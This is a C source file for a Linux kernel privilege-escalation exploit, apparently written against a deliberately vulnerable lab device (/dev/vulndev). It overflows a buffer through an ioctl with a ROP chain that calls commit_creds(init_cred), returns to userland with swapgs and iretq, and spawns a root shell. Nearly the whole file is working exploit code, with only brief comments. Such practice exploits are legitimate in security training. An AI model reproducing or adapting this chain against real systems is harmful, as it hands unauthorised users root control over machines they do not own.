/* buffer overflow rop code
 * on the host, run: gcc -static -no-pie -O2 -o rop_code rop_code.c */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <stdint.h>
#include <string.h>
#include <sys/ioctl.h>
#include <fcntl.h>

/* payload declares */
unsigned char payload[528];
size_t off = 0;

/* module declares */
struct v_req {
    unsigned long len;
    void *buf;
};
#define VULN_OVERFLOW _IOW('V', 1, struct v_req)
struct v_req req;

/* save the state for returning to userland */
unsigned long user_cs, user_ss, user_rflags, user_rsp;
static void save_state(void)
{
    __asm__ volatile(
        "movq %%cs,  %0\n"
        "movq %%ss,  %1\n"
        "movq %%rsp, %2\n"
        "pushfq\n"
        "popq  %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_rsp), "=r"(user_rflags)
        :: "memory");
}

/* paste outputs for privesc demo purposes */
static void show_creds(const char *text)
{
    printf("[%s] uid=%d euid=%d  gid=%d egid=%d\n", text, getuid(), geteuid(),
            getgid(), getegid());
}

/* function to return to once cf is hijacked */
static void get_shell(void)
{
    /* hopefully root */
    show_creds("after ioctl()");

    if (geteuid() == 0) {
        printf("rooted! :)\n");
        execl("/bin/sh", "sh", NULL);
    }
    else {
        printf(":( still unprivileged\n");
    }

}

/* formatter for 64 bit addrs */
static void pointifier(unsigned char *buff, size_t *off, uint64_t v)
{
    /* write in little endian/native order */
    memcpy(buff + *off, &v, 8);
    *off += 8;
}

int main(void)
{
    save_state();
    /* fix alignment */
    user_rsp = (user_rsp & ~0xFUL) - 8;
    show_creds("before ioctl()");

    /* junk in the real buffer */
    memset(payload, 'E', 128);
    off = 128;
    /* load with the addresses, unsigned long casted */
    pointifier(payload, &off, 0xffffffff812a662dUL); /* pop rdi; ret; */
    pointifier(payload, &off, 0xffffffff82a52fa0UL); /* init_cred */
    pointifier(payload, &off, 0xffffffff810bd790UL); /* commit_creds */
    pointifier(payload, &off, 0xffffffff81ece7d8UL); /* swapgs; jmp <ret>; */
    pointifier(payload, &off, 0xffffffff81038e4dUL); /* iretq */
    /* restore userspace state by calling our new closeout */
    pointifier(payload, &off, (uint64_t)get_shell);  /* RIP */
    pointifier(payload, &off, user_cs); /* CS */
    pointifier(payload, &off, user_rflags); /* RFLAGS */
    pointifier(payload, &off, user_rsp); /* RSP */
    pointifier(payload, &off, user_ss); /* SS */

    printf("Calling ioctl... Override it into pop rdi; ret;"
           " commit_creds(&init_cred), then returning to userland\n");

    /* call ioctl with our payload, triggering bug */
    int fd = open("/dev/vulndev", O_RDWR);
    if (fd == -1) {
        printf("you broke something :(\n");
        return 1;
    }
    req.len = off;
    req.buf = payload;
    ioctl(fd, VULN_OVERFLOW, &req);

    return 0;
}
